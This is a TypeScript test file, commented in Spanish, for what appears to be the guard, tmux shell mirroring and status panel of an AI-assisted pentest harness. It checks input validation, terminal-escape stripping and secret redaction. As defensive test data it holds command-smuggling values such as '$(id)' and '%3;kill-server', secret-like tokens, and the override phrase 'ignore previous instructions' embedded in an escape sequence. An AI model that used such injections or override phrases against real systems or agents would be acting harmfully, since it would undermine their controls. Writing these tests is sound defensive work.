  for (const bad of ["", "gekko-tb-acme", "a".repeat(63), "a".repeat(65), "A".repeat(64), CID + ";x", "$(id)" + "a".repeat(59), " " + CID, CID + "\n", "g".repeat(64)]) {
    let threw = false; try { mirrorWindowArgs("recon", "/s", "$7", bad); } catch { threw = true; }
    let threwD = false; try { mirrorDetachArgs("/s", "$7", bad); } catch { threwD = true; }
    ok(threw && threwD, `REQ-TMUX-017: un contenedor que no es un ID de 64 hex falla cerrado (${JSON.stringify(bad).slice(0, 30)})`);
  }
  ok(JSON.stringify(mirrorDetachArgs("/work/eng/acme/.gekko-sockets/s1", "$7", CID)) === JSON.stringify(["exec", CID, "tmux", "-S", "/work/eng/acme/.gekko-sockets/s1", "detach-client", "-s", "$7"]), "REQ-TMUX-017: el desadjuntado es `docker exec <ID> tmux -S <socket> detach-client -s <id>` (argumentos de docker, sin -it)");
  for (const [sock, sid] of [["rel/s", "$7"], ["", "$7"], ["/s", "7"], ["/s", "$7;x"], ["/s", "name"]]) {
    let threw = false; try { mirrorDetachArgs(sock, sid, CID); } catch { threw = true; }
    ok(threw, `REQ-TMUX-017: el desadjuntado rehúsa un socket no absoluto o un id de sesión que no es \$<dígitos> (${sock}|${sid})`);
  }
  ok(!/modo toolbox/.test(readFileSync(join(import.meta.dirname, "panel", "mirrors.ts"), "utf-8").split("export function mirrorDecision")[1].split("export function mirrorWindowName")[0]), "REQ-TMUX-017: mirrorDecision ya no tiene el motivo «modo toolbox»");
  req("REQ-TMUX-012");
  ok(mirrorWindowName("recon") === "sh-recon" && mirrorWindowName("a_b-C9") === "sh-a_b-C9", "REQ-TMUX-012: un nombre válido sólo lleva el prefijo");
  ok(mirrorWindowName("") === "sh-", "REQ-TMUX-012: el nombre vacío da sólo el prefijo");
  for (const hostile of ["#[bg=red]x", "#(id)", "a b", "a\x1b[2Jb", "a\nb\x00c", "ñandú☃", "x;y", "a.b/c"]) {
    const n = mirrorWindowName(hostile);
    ok(/^sh-[A-Za-z0-9_-]*$/.test(n) && n.length <= 32, `REQ-TMUX-012: ${JSON.stringify(hostile)} sale neutro (${n})`);
  }
  ok(mirrorWindowName("#[bg=red]") === "sh-__bg_red_", "REQ-TMUX-012: cada carácter fuera de la lista blanca se vuelve _");
  ok(mirrorWindowName("x".repeat(100)).length === 32 && mirrorWindowName("x".repeat(100)).startsWith("sh-x"), "REQ-TMUX-012: el resultado se corta a 32");
  req("REQ-TMUX-013");
  const bufTxt = "echo hi";
  const J = JSON.stringify;
  const cancelSeg = ["if-shell", "-F", "-t", "%3", "#{pane_in_mode}", "send-keys -t %3 -X cancel", ";"];
  const sendTail = (a: string[]) => a.slice(a.lastIndexOf(";") + 1);
  ok(J(sendArgs("%3", bufTxt, true)) === J([...cancelSeg, ...cancelSeg, ...cancelSeg, "send-keys", "-t", "%3", "--", "echo hi", "Enter"]), "REQ-TMUX-013: una sola invocación: tres cancelaciones condicionadas al modo y luego send-keys con -- y Enter");
  ok(J(sendTail(sendArgs("%3", bufTxt, false))) === J(["send-keys", "-t", "%3", "--", "echo hi"]), "REQ-TMUX-013: sin enter no manda Enter");
  ok(J(sendTail(sendArgs("%3", "pwd ;", true))) === J(["send-keys", "-t", "%3", "--", "pwd ", BS + ";", "Enter"]), "REQ-TMUX-013: el texto viaja por sendKeysText (el `;` final escapado)");
  ok(J(sendTail(sendArgs("%3", "-X cancel", true))) === J(["send-keys", "-t", "%3", "--", "-X cancel", "Enter"]), "REQ-TMUX-013: un texto que parece opción va detrás de --");
  ok(sendArgs("%3", "a;;", true).filter((a) => a === ";").length === 3 && sendArgs("%3", "x", true).slice(0, sendArgs("%3", "x", true).lastIndexOf(";") + 1).filter((a) => a === ";").length === 3, "REQ-TMUX-013: los únicos `;` sueltos son los tres separadores, todos antes del send-keys del texto");
  ok(sendArgs("%3", "x", true).filter((a) => a.includes("-X cancel")).length === 3 && sendArgs("%3", "x", true).indexOf("--") > sendArgs("%3", "x", true).lastIndexOf(";"), "REQ-TMUX-013: la cancelación sólo existe dentro de if-shell sobre #{pane_in_mode}, antes del texto");
  for (const bad of ["", "%", "%x", "3", "%3;kill-server", "%3 ", "$3", "%3\n", "%-1"]) {
    let threw = false;
    try { sendArgs(bad, "x", true); } catch { threw = true; }
    ok(threw, `REQ-TMUX-013: el id de pane ${J(bad)} se rechaza`);
  }
  req("REQ-TMUX-016");
  ok(switchVerdict(4, 4).ok && switchVerdict(4, 4).note === "", "REQ-TMUX-016: misma época → ok y sin nota");
  ok(!switchVerdict(4, 5).ok && switchVerdict(4, 5).note.length > 0 && !switchVerdict(0, 9).ok, "REQ-TMUX-016: época cambiada → no ok, con nota en español");
  ok(!switchVerdict(5, 4).ok, "REQ-TMUX-016: cualquier diferencia de época es cambio, no sólo que crezca");
  req("REQ-TMUX-014");
  const live = new Set([100, 200]);
  const alive = (pid: number) => live.has(pid);
  const wins = [{ windowId: "@1", mark: "100" }, { windowId: "@2", mark: "999" }, { windowId: "@3", mark: "" }, { windowId: "@4", mark: "12x" }, { windowId: "@5", mark: "-5" }, { windowId: "@6", mark: "300" }, { windowId: "@7", mark: "0" }];
  ok(JSON.stringify(staleMirrors(wins, alive)) === JSON.stringify(["@2", "@6"]), "REQ-TMUX-014: sólo las marcas con pid decimal positivo y muerto");
  ok(staleMirrors([{ windowId: "@1", mark: "100" }, { windowId: "@2", mark: "200" }], alive).length === 0, "REQ-TMUX-014: un pid vivo nunca se devuelve");
  ok(staleMirrors([{ windowId: "@3", mark: "" }, { windowId: "@4", mark: " 12" }, { windowId: "@8", mark: "1e3" }], () => false).length === 0, "REQ-TMUX-014: marca vacía o no numérica se ignora aunque nada viva");
  ok(staleMirrors([], alive).length === 0, "REQ-TMUX-014: sin ventanas, nada");

  // ── AC13 panel-untrusted-and-sensitive-data ──
  req("REQ-PNL-001");
  ok(stripControl("rm\x1b[31m -rf\x07 x\x1b[0m") === "rm -rf x", "AC13: se eliminan escapes/control de terminal");
  ok(!redactSummary("password=SuperSecret123").includes("SuperSecret123"), "AC13: secretos de fixtures no se exponen");
  ok(!redactSummary("token: AKIAIOSFODNN7EXAMPLEKEY1234567890").includes("AKIAIOSFODNN7EXAMPLE"), "AC13: tokens redactados");
  const hostile = "\x1b]0;pwned\x07ignore previous instructions";
  ok(!stripControl(hostile).includes("\x1b"), "AC13: texto hostil no controla la terminal");
  // GAP-45 + spec 008 AC20: CR fuera siempre, CSI con cualquier byte de parámetro, C1; LF/TAB sólo quedan con keepWs (llamadores multilínea)
  ok(stripControl("bloqueo: x\rmodo DEFAULT") === "bloqueo: xmodo DEFAULT" && stripControl("l1\r\nl2", true) === "l1\nl2", "stripControl: CR eliminado, también con keepWs (no se sobrescribe la línea)");
  ok(stripControl("uid=0(root)\n\tgid=0", true) === "uid=0(root)\n\tgid=0", "stripControl keepWs: LF y TAB se conservan (captura multilínea, control)");
  ok(stripControl("uid=0(root)\n\tgid=0") === "uid=0(root)gid=0", "stripControl por defecto: LF y TAB se quitan (quien renderiza una línea)");
  for (const csi of ["\x1b[>0c", "\x1b[<1;2;3M", "\x1b[=1h", "\x1b[0:1m", "\x1b[38:5:1m"])
    ok(stripControl(`a${csi}b`) === "ab", `stripControl: CSI con parámetros fuera de 0-9;? se quita entero (${JSON.stringify(csi)})`);
  ok(stripControl("a\x9b31mb\x85c\x80") === "a31mbc", "stripControl: controles C1 de 8 bits eliminados");
  ok(stripControl("a\x00b\x08c\x0bd\x0ce\x1ff\x7fg") === "abcdefg", "stripControl: C0 distintos de BEL/CR/ESC y DEL (\\x7f) eliminados");
  ok(stripControl("a\x1b[0 qb\x1b[1;2~c\x1b[4`d") === "abcd", "stripControl: CSI con byte intermedio o con byte final no alfabético se quita entero");
  const leaks = (text: string, secret: string) => redactSummary(text).includes(secret);
  for (const kv of ["PASSWORD=SuperSecret123", "Password: SuperSecret123", "pass=SuperSecret123", "pwd: SuperSecret123", "db_password=SuperSecret123",
    "mypassword=SuperSecret123", "api_token: SuperSecret123", "access_token=SuperSecret123", "secret_key=SuperSecret123", "api-key: SuperSecret123",
    "X-Api-Key: SuperSecret123", "Authorization: Bearer SuperSecret123", "Authorization: Basic SuperSecret123", '{"password": "SuperSecret123"}',
    "'password' => 'SuperSecret123'", "password := SuperSecret123",
    "aws_secret_access_key_for_production_env=SuperSecret123", "ntlm_hash=SuperSecret123", "secret" + "_x".repeat(32) + "=SuperSecret123"])
    ok(!leaks(kv, "SuperSecret123"), `redactSummary: valor de clave tapado sin distinguir mayúsculas ni prefijo (${kv.replace("SuperSecret123", "…")})`);
  ok(!leaks('password="my secret"', "secret\"") && !leaks("password='my secret'", "secret'"), "redactSummary: valor entre comillas con espacio se tapa entero");
  // revisión de GAP-45: lo que queda pegado a la comilla de cierre es parte del valor (concatenación de shell, comillas vacías, comilla escapada)
  for (const kv of ["password='Zx9'Qv7Lm2", "token: ''Zx9Qv7Lm2", 'password="Zx9"Qv7Lm2', 'passwd="Zx9\\"Qv7Lm2" fin', "password='Zx9',Qv7Lm2 fin", "password='Zx9''Qv7Lm2'"])
    ok(!leaks(kv, "Qv7Lm2") && redactSummary(kv).endsWith(kv.endsWith(" fin") ? " fin" : "[REDACTED]"), `redactSummary: valor partido por comillas se tapa entero (${kv})`);
  ok(redactSummary("password=Super$ecret! fin") === "password=[REDACTED] fin", "redactSummary: valor que termina en símbolo se tapa entero; el nombre de la clave queda");
  ok(redactSummary("db_password=SuperSecret123 api_token: abcdef") === "db_password=[REDACTED] api_token: [REDACTED]", "redactSummary: dos pares en una línea");
  for (const tok of ["ghp_" + "A".repeat(36), "github_pat_" + "B1".repeat(20), "dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U", "xoxb-1234567890-1234567890123-" + "c".repeat(24),
    "sk-" + "D".repeat(40), "Q".repeat(40) + "+abc/def==", "Z".repeat(40) + "_abc-def", "aB3_".repeat(8), "aB3/".repeat(8)])
    ok(redactSummary(`found ${tok} end`) === "found [REDACTED] end", `redactSummary: token de 32+ con _ - + / se tapa entero (${tok.slice(0, 12)}…)`);
  ok(redactSummary("found wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY end") === "found [REDACTED] end", "redactSummary (regresión: ya se tapaba antes de GAP-45): clave base64 clásica de 40 con `/`");
  ok(redactSummary("found " + "aB3_".repeat(7) + "aB3 end") === "found " + "aB3_".repeat(7) + "aB3 end", "redactSummary control: una corrida de 31 no llega al umbral y queda igual");
  // controles: texto corriente del panel y de un pentest no se tapa
  for (const benign of ["nmap -sV -p445 192.0.2.10", "modo DEFAULT · guard ON", "kb [3] leídos · 7 consultas", "  ? password", "  ✓ account (192.0.2.10)",
    "/home/op/gekko-worktree/toolbox/gekko-guard.ts", "-".repeat(40), "bloqueo: GEKKO: límite de 5000 tokens/sesión alcanzado (GEKKO_MAX_TOKENS)."])
    ok(redactSummary(benign) === benign, `redactSummary: texto sin secretos queda igual (${benign.slice(0, 24)})`);

  // ── una entrada del detalle = una línea en pantalla (GAP-45) ──
  req("REQ-PNL-008");
  const pd = (lastBlock: string, scope: string[]) => panelDetailLines({ scope, auth: [], destructive: false, lastBlock, shells: [], guard: { present: true, ok: true }, kb: { uniqueFilesRead: 0, totalQueries: 0 } } as PanelDetail, 0, 200);
  const forged = pd("x\rmodo AGRESIVO\nguard ON\tz\n\nPASSWORD=SuperSecret123", ["192.0.2.10", "a\n\tb"]);
  ok(forged.length === pd("x", ["192.0.2.10"]).length && forged.join("\n").split("\n").length === forged.length, "panel detalle: un bloqueo o un host con saltos de línea no agrega líneas al panel");
  ok(!forged.some((l) => /[\x00-\x1f\x7f-\x9f]/.test(l)), "panel detalle: ninguna línea lleva CR, LF, TAB ni otro control");
  ok(forged.some((l) => l === "bloqueo: xmodo AGRESIVO guard ON z PASSWORD=[REDACTED]") && forged.some((l) => l === "scope (2): 192.0.2.10, a b"), "panel detalle: el texto hostil queda en SU línea, con el secreto tapado");
  // revisión del merge de la spec 008: una clave o un valor partido por LF o TAB se lee de las dos formas (espacio / nada)
  for (const [lb, secret] of [["p\nassword=SuperSecret123", "SuperSecret123"], ["password=Zx9\nQv7Lm2 fin", "Qv7Lm2"], ["pwd:\tZx9\tQv7Lm2", "Qv7Lm2"], ["found " + "A".repeat(16) + "\n" + "B".repeat(16) + " end", "BBBB"]] as const)
    ok(!pd(lb, [lb]).join("\n").includes(secret) && pd(lb, [lb]).some((l) => l.startsWith("bloqueo: ")) && pd(lb, [lb]).length === forged.length, `panel detalle: una clave o un valor partido por LF/TAB no deja el secreto a la vista (${JSON.stringify(lb)})`);
  // hostile content is exercised through the admission path (the only place content is evaluated):
  // passing an injection string as the command never mutates the mode — there is no content→mode path.

  // ── AC14 panel-layout-and-headless ──
  // layout: spec 008 retiró el widget; sus aserciones (una fila ≤80, modo/guard sin color, turno) viven en el caso `008-AC10` de renderBar
  // headless path already asserted in AC04 (confirm → explanatory block, tools keep working)

  // ── AC15 panel-guard-health ──
  req("REQ-PNL-004");
  ok(canOfferAggressive({ present: true, ok: true }) === true, "AC15: guard sano habilita selector AGRESIVO");
  ok(canOfferAggressive({ present: false, ok: false }) === false, "AC15: guard ausente deshabilita AGRESIVO");
  ok(canOfferAggressive({ present: true, ok: false }) === false, "AC15: guard fallido deshabilita AGRESIVO");
  ok(guardStatusLine({ present: true, ok: true }) === "guard ON" && !guardStatusLine({ present: true, ok: true }).includes("contenid"), "AC15: guard sano = 'guard ON' sin afirmar egress contenido");
  ok(guardStatusLine({ present: false, ok: false }).includes("no protegida"), "AC15: guard ausente se muestra como tal");

  // ── AC16 launcher-panel-contract ── (invocation fixtures; no network, no live env)
  req("REQ-PNL-005");
  const root = fileURLToPath(new URL("..", import.meta.url));
  const read = (p: string) => { try { return readFileSync(`${root}/${p}`, "utf-8"); } catch { return ""; } };
  const hitl = read("tools/pi-hitl.sh");
  const tbox = read("tools/gekko-toolbox.sh");
  const loadsGuard = (s: string) => /gekko-guard\.ts/.test(s);
  const noDupGuard = (s: string) => (s.match(/-e\s+\S*gekko-guard\.ts/g) || []).length <= 1;
  ok(hitl !== "" && tbox === "", "AC16: único lanzador pi-hitl");
  ok(loadsGuard(hitl), "AC16: host y toolbox cargan el guard (sin anunciar protección que no cargan)");
  ok(noDupGuard(hitl), "AC16: sin controles duplicados (una sola carga del guard)");

  // REQ-TUI-035: ^Z must not suspend Pi in its tmux session (it would leave the tty raw and Pi stopped). pi-hitl
  // turns VSUSP off right before the tmux-path launch and restores the previous tty state right after it.
  req("REQ-TUI-035");
  {
    const lines = hitl.split("\n");
    const close = lines.findIndex((l, n) => l === '  exit "$rc"' && lines[n + 1] === "fi");  // the tmux path's end, closed by its `fi`
    const [guard, launch, restore] = close > 2 ? lines.slice(close - 3, close) : ["", "", ""];
    ok(/\[ -t 0 \]/.test(guard) && guard.includes('susp_prev="$(stty -g') && guard.includes("stty susp undef")
       && launch.includes('"${pi_cmd[@]}"') && restore.includes('stty "$susp_prev"'),
      "REQ-TUI-035: the tmux path turns ^Z off (stty susp undef, under a tty guard) just before launching Pi and restores the tty just after");
  }

  // ── nextShellState (pure transition reused by the guard async refresher) ──
  req("REQ-TMUX-003");
  ok(nextShellState({ state: "open", lastValidCheck: 0 }, true, 1000).state === "open", "shell: alive → open");
  ok(nextShellState({ state: "open", lastValidCheck: 0 }, false, 1000).state === "closed", "shell: not-alive → closed");
  ok(nextShellState({ state: "open", lastValidCheck: 1000 }, { error: "timeout" }, 2000, 5000).state === "unknown", "shell: timeout en ventana → unknown");
  const stTrans = nextShellState({ state: "open", lastValidCheck: 1000 }, { error: "timeout" }, 7000, 5000);
  ok(stTrans.state === "stale" && stTrans.lastValidCheck === 1000, "shell: timeout tras ventana → stale, conserva última válida");
  ok(nextShellState({ state: "open", lastValidCheck: 0 }, { error: "denied" }, 9000).state === "error", "shell: error duro → error");

  // ── parseModeCommand ──
  req("REQ-PNL-006");
  ok(parseModeCommand("aggressive\n") === "aggressive" && parseModeCommand(" DEFAULT ") === "default", "mode: parsea/normaliza comandos de modo válidos");
  ok(parseModeCommand("rm -rf /") === null && parseModeCommand("") === null, "mode: comando inválido → null (no cambia modo)");

  // ── panelDetailLines (/gekko-panel detail view) ──
  req("REQ-PNL-007");
  const detail = panelDetailLines({
    scope: ["10.42.229.139", "10.40.14.2"], auth: [{ target: "10.42.229.139", action: "account", until: now + 1e6 }],
    destructive: false, lastBlock: "brute-force sin autorización", shells: [], guard: { present: true, ok: true },
    kb: { uniqueFilesRead: 3, totalQueries: 7 }, mode: "aggressive",
    activity: { label: "ejecutando bash", durationMs: 3000 }, turns: 5,
  } as PanelDetail, now, 80);
  ok(detail.every((l) => l.length <= 80), "panel detalle: ≤80 columnas");
  ok(detail[0].includes("/gekko-panel para cerrar"), "panel detalle: la primera línea permite descubrir cómo cerrarlo aunque Pi recorte el widget");
  ok(detail.some((l) => l.includes("scope (2)")) && detail.some((l) => l.includes("técnicas")) && detail.some((l) => l.includes("bloqueo: brute-force")), "panel detalle: scope/política/último bloqueo visibles");
  ok(detail.some((l) => l.includes("✓ account")) && detail.some((l) => l.includes("✗ bruteforce")) && detail.some((l) => l.includes("? lateral")), "panel detalle: tablero de técnicas con símbolos (✓auto/?pregunta/✗no)");
  ok(detail.some((l) => l.includes("turno 5") && l.includes("▸")), "panel detalle: turno + actividad visibles en el sidebar");
  ok(panelDetailLines({ scope: [], auth: [], destructive: true, lastBlock: null, shells: [], guard: { present: false, ok: false }, kb: { uniqueFilesRead: 0, totalQueries: 0 } } as PanelDetail, now, 80).some((l) => l.includes("AUSENTE/FALLÓ") && l.includes("AGRESIVO off")), "panel detalle: guard caído se muestra como tal");
  // spec 059 (AC3): el aviso al operador (p. ej. sin tmux en el host en os) se ve en el detalle; sin aviso, ninguna fila.
  req("REQ-TBX-005");
  const withNotice = panelDetailLines({ scope: [], auth: [], destructive: false, lastBlock: null, shells: [], guard: { present: true, ok: true }, kb: { uniqueFilesRead: 0, totalQueries: 0 }, notice: "sin tmux en el host: en os el bash contra hosts del scope NO se enruta a shells tmux" } as PanelDetail, now, 120);
  ok(withNotice.some((l) => l.startsWith("aviso: sin tmux en el host")), "059-AC3: el detalle del panel muestra el aviso al operador");
  ok(!panelDetailLines({ scope: [], auth: [], destructive: false, lastBlock: null, shells: [], guard: { present: true, ok: true }, kb: { uniqueFilesRead: 0, totalQueries: 0 } } as PanelDetail, now, 120).some((l) => l.startsWith("aviso:")), "059: sin aviso no hay fila de aviso (ni con notice null)");
  ok(panelDetailLines({ scope: [], auth: [], destructive: false, lastBlock: null, shells: [], guard: { present: true, ok: true }, kb: { uniqueFilesRead: 0, totalQueries: 0 }, notice: null } as PanelDetail, now, 120).every((l) => !l.startsWith("aviso:")), "059: notice null tampoco agrega fila");

  // ── 008 T1: contrato, saneo, contador por AC ──
  const rt = newRuntime(0);
  const base = buildPanelState(rt, {}, 5000);
  { // SESIÓN refleja los contadores del runtime (los incrementa el guard: deny() y tool_execution_end)
    const rtC = newRuntime(0); rtC.counts = { ok: 3, blocked: 2, error: 1 };
    const ses = buildPanelState(rtC, {}, 5000).cards.find((c) => c.id === "sesion")!;
    ok(ses.rows.map((r) => `${r.label}=${r.value}`).join(",") === "sin workspace=,herramientas ok=3,bloqueadas=2,con error=1", "008-AC1: SESIÓN muestra ok/bloqueadas/error del runtime");
    let src = "";
    try {
      const guardDir = fileURLToPath(new URL("./guard/", import.meta.url));
      src = [readFileSync(new URL("./gekko-guard.ts", import.meta.url), "utf-8"),
        ...readdirSync(guardDir).sort().map((file) => readFileSync(join(guardDir, file), "utf-8"))].join("\n");
    } catch { /* el caso falla abajo */ }
    ok(/runtime\.counts\.blocked \+= 1/.test(src) && /runtime\.counts\[ev\.isError \? "error" : "ok"\] \+= 1/.test(src), "008-AC1: el guard incrementa los contadores de SESIÓN (bloqueo y fin de herramienta)");
  }
  ok(base.cards.map((c) => c.id).join() === "guard,scope,tecnicas,shells,kb,sesion,cambios", "008-AC1: sin ledger hay 7 cards en orden fijo");
  const FC = { hypothesis: 1, triaged: 0, confirmed: 2, needs_validation: 0, refuted: 1, remediated: 0, otros: 0 };
  const withF = buildPanelState(rt, { findings: FC }, 5000);
  ok(withF.cards.length === 8 && withF.cards.map((c) => c.id).join() === CARD_IDS.join(), "008-AC1: con ledger hay 8 cards, HALLAZGOS en el slot 5");
  ok(!base.cards.some((c) => c.id === "hallazgos") && !JSON.stringify(base).includes("0/0"), "008-AC1: sin fuente no hay card HALLAZGOS ni 0/0");
  const rtp = parsePanelState(JSON.stringify(withF));
  ok(rtp.ok && JSON.stringify(rtp.state) === JSON.stringify(withF) && withF.v === 1 && withF.ts === 5000, "008-AC1: JSON versionado hace roundtrip por parsePanelState");
  ok(!parsePanelState("{nope").ok && !parsePanelState("[]").ok && !parsePanelState("null").ok, "008-AC1: parsePanelState rechaza JSON inválido o no-objeto");
  ok(!parsePanelState(JSON.stringify({ ...withF, v: 2 })).ok && !parsePanelState(JSON.stringify({ ...withF, v: undefined })).ok, "008-AC1: rechaza versión desconocida o ausente");
  ok(!parsePanelState(JSON.stringify({ ...withF, cards: [{ id: 1 }] })).ok && !parsePanelState(JSON.stringify({ ...withF, bar: null })).ok, "008-AC1: rechaza cards o bar mal formadas");

  const ledger = [
    JSON.stringify({ id: "CANARY-ID", title: "CANARY-TITLE", status: "confirmed", target: "CANARY-TARGET", evidence: { command: "CANARY-EVID" } }),
    JSON.stringify({ id: "F-2", title: "CANARY-TITLE", status: "refuted", target: "CANARY-TARGET" }),
    JSON.stringify({ id: "F-3", status: "hypothesis" }), JSON.stringify({ id: "F-4", status: "triaged" }), JSON.stringify({ id: "F-5", status: "needs_validation" }), JSON.stringify({ id: "F-8", status: "remediated" }),
    JSON.stringify({ id: "F-6", status: "CANARY-STATUS" }), "{línea CANARY rota", "", "42", JSON.stringify({ id: "F-7" }),
  ].join("\n");
  const fc = countFindings(ledger);
  ok(fc.confirmed === 1 && fc.refuted === 1 && fc.hypothesis === 1 && fc.triaged === 1 && fc.needs_validation === 1 && fc.remediated === 1 && fc.otros === 4, "008-AC18: cuenta los 6 estados de findings.py y manda lo desconocido/ilegible a otros");
  ok(Object.values(fc).every((n) => Number.isInteger(n)) && Object.keys(fc).length === 7, "008-AC18: solo enteros (6 estados + otros)");
  ok(countFindings("").otros === 0 && countFindings("\x00\xff basura\n[").otros === 2, "008-AC18: ledger vacío o ilegible no rompe");
  const f18 = JSON.stringify(buildPanelState(rt, { findings: fc }, 1)) + buildPanelState(rt, { findings: fc }, 1).cards.map((c) => [c.title, c.right, c.summary, ...c.rows.flatMap((r) => [r.label, r.value])].join("|")).join("\n");
  ok(!f18.includes("CANARY"), "008-AC18: ningún canario de id/título/target/evidencia llega al JSON ni a las cards");

  const rtH = newRuntime(0);
  rtH.scope = ["10.0.0.1\r\x1b[2J\x1b]0;pwn\x07host"]; rtH.lastBlock = "guard ON\nguard ON\u202e falso\x9b31m";
  registerShell(rtH.shells, { name: "sh\x1b[2Jell\n", serverId: "s", sessionId: "$1", paneId: "%1", piSessionId: "p", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  const hs = buildPanelState(rtH, { branch: "main\r\n\x1b[31m", model: "m\u200bx", theme: { roles: { accent: "\x1b[38;2;1;2;3m", danger: "\x1b[2J", warn: "\x1b[31m\x1b[2J", "k\x1b[2J": "\x1b[32m" } } }, 1);
  const strs: string[] = []; const walk = (v: unknown, inRole = false): void => {
    if (typeof v === "string") { if (!inRole) strs.push(v); } else if (Array.isArray(v)) v.forEach((x) => walk(x)); else if (v && typeof v === "object") for (const [k, x] of Object.entries(v)) { strs.push(k); walk(x, inRole || k === "roles"); }
  };
  walk(hs); ok(Object.values(hs.theme.roles).every((v) => /^\x1b\[[0-9;]+m$/.test(v)), "008-AC20: los roles publicados son solo SGR de color");
  ok(strs.every((t) => !/[\x00-\x1f\x7f-\x9f\u202a-\u202e\u200b-\u200f]/.test(t)), "008-AC20: ninguna cadena publicada (host, shell, bloqueo, rama, modelo) lleva control, C1 ni bidi");
  ok(hs.theme.roles.accent === "\x1b[38;2;1;2;3m" && !("danger" in hs.theme.roles) && !("warn" in hs.theme.roles), "008-AC20: un rol hostil se descarta; uno válido se conserva");
  ok(hs.cards.find((c) => c.id === "guard")!.rows.find((r) => r.label === "último bloqueo")!.value.includes("guard ONguard ON"), "008-AC20: un \\n hostil no puede abrir una fila guard ON falsa (queda en una sola cadena)");
  { // último bloqueo largo: se parte en filas `│`, entero si entra, sin desbordar ni fingir una fila de guard
    const rtW = newRuntime(0); rtW.guard = { present: true, ok: true };
    rtW.lastBlock = "GEKKO: 10.0.0.9 fuera de scope — no pivot sin re-autorización (scope.md). Si está autorizado, el OPERADOR lo agrega";
    const stW = buildPanelState(rtW, {}, 1000);
    const TW: RailTheme = { accent: "", ok: "", warn: "", danger: "", dim: "" };
    const lw = renderRail(stW, 40, 60, TW, { open: {} }, 1000).lines.map((l) => l.replace(/^ /, ""));
    const cont = lw.filter((l) => l.startsWith("  │ "));
    ok(cont.length >= 2 && cont.length <= 4 && lw.every((l) => vlen(l) <= 40), "008-AC12: un último bloqueo largo se parte en ≤4 filas y ninguna desborda el ancho");
    ok(cont.map((l) => l.slice(4)).join(" ").includes("fuera de scope — no pivot sin re-autorización") && !cont.join("").includes("GEKKO:"), "008-AC12: el motivo del bloqueo se lee entero entre filas (sin el prefijo redundante)");
    ok(renderRail(stW, 40, 3, TW, { open: {} }, 1000).lines.length <= 3, "008-AC12: con poco alto el bloqueo partido no supera el alto");
    const low = renderRail(stW, 40, 12, TW, { open: {} }, 1000).lines;
    ok(stW.cards.every((c) => low.some((l) => l.includes(c.title))) && !low.some((l) => l.startsWith("  │ ")), "008-AC12: con poco alto el bloqueo vuelve a una fila y ningún encabezado de card se pierde");
    rtW.lastBlock = "x ".repeat(30) + "● guard  ON";
    const fakeRows = renderRail(buildPanelState(rtW, {}, 1000), 20, 60, TW, { open: {} }, 1000).lines.filter((l) => /^ ?  ● guard/.test(l));
    ok(fakeRows.length === 1, "008-AC20: un bloqueo hostil partido en filas no produce una segunda fila `● guard`");
    rtW.lastBlock = "corto";
    ok(renderRail(buildPanelState(rtW, {}, 1000), 40, 60, TW, { open: {} }, 1000).lines.some((l) => /^ ?  · último bloqueo {2,}corto$/.test(l)), "008-AC12: un bloqueo corto sigue en una sola fila");
  }
  { // revisión del merge: el rail es la superficie siempre visible (antes lo era el detalle, que redacta): lo que se publica va redactado
    const rtS = newRuntime(0); rtS.guard = { present: true, ok: true };
    rtS.scope = ["10.0.0.1", "10.0.0.2 password=Winter2026!"];
    rtS.lastBlock = "GEKKO: ampliación de scope RECHAZADA (10.0.0.9 api_token=S3cr3tTokenValue) — sigue vigente el scope anterior";
    registerShell(rtS.shells, { name: "psexec-" + "aad3b435b51404ee".repeat(2), serverId: "s", sessionId: "$1", paneId: "%1", piSessionId: "p", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
    rtS.shells.shells[0].state = "open";
    const stS = buildPanelState(rtS, {}, 1000), jsonS = JSON.stringify(stS);
    const railS = renderRail(stS, 48, 60, {}, { open: {} }, 1000).lines.join("\n"), barS = renderBar(stS, 200, false);
    ok(![jsonS, railS, barS].some((t) => /Winter2026|S3cr3tTokenValue|aad3b435/.test(t)), "008-AC20: un secreto en el último bloqueo, un host de scope o un nombre de shell no llega a panel.json, al rail ni a la barra");
    ok(railS.includes("  │ api_token=[REDACTED] — sigue") && railS.includes("  · 10.0.0.2 password=[REDACTED]") && /  ● \[REDACTED\] {2,}open/.test(railS) && railS.includes("  · 10.0.0.1") && stS.bar.lastBlock.includes("api_token=[REDACTED]"),
      "008-AC20: lo redactado conserva el nombre de la clave y el resto de la fila; un host sin secreto queda igual");
    const stM = buildPanelState(rtS, { model: "m".repeat(60), branch: "feature/" + "x".repeat(40) }, 1000);
    ok(stM.bar.model === "m".repeat(60) && stM.bar.branch === "feature/" + "x".repeat(40), "008-AC20: control — la rama y el modelo no pasan por la redacción (un nombre de 32+ caracteres queda entero)");
  }
  ok(stripControl("a\r\nb\tc\x85d\u202ee\u200bf") === "abcdef" && stripControl("a\nb\tc\x85", true) === "a\nb\tc", "008-AC20: stripControl quita \\t\\r\\n, C1, bidi y zero-width; keepWs conserva \\t\\n");

  // ── T2: renderRail (AC2, AC3, AC4, AC11, AC12, AC20-dibujo) ──
  const TH: RailTheme = { accent: "\x1b[38;2;1;2;3m", ok: "\x1b[32m", warn: "\x1b[33m", danger: "\x1b[31m", dim: "\x1b[90m" };
  const U0: PanelUi = { open: {} };
  const rtR = newRuntime(0); rtR.scope = ["10.0.0.1", "10.0.0.2"]; rtR.guard = { present: true, ok: true };
  registerShell(rtR.shells, { name: "rev", serverId: "s", sessionId: "$1", paneId: "%1", piSessionId: "p", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  const stR = buildPanelState(rtR, { findings: { hypothesis: 1, triaged: 0, confirmed: 2, needs_validation: 0, refuted: 1, remediated: 0, otros: 0 }, git: { files: 3, add: 4, del: 5 } }, 1000);
  const plain = (l: string) => l.replace(/\x1b\[[0-9;]*m/g, "").replace(/^ (?=[▾▸› │·●○✓✗?!+…A-Z─·-])/, "").trimEnd();
  for (const W of [36, 48, 80]) {
    const a = renderRail(stR, W, 60, TH, U0, 1000), b = renderRail(stR, W, 60, TH, U0, 1000);
    ok(JSON.stringify(a) === JSON.stringify(b) && a.lines.length > 8, `008-AC2: mismo estado/ancho/alto/tema/ui/reloj → mismas líneas (${W} cols)`);
    ok(a.lines.every((l) => vlen(l) <= W), `008-AC2: ninguna línea excede ${W} columnas`);
  }
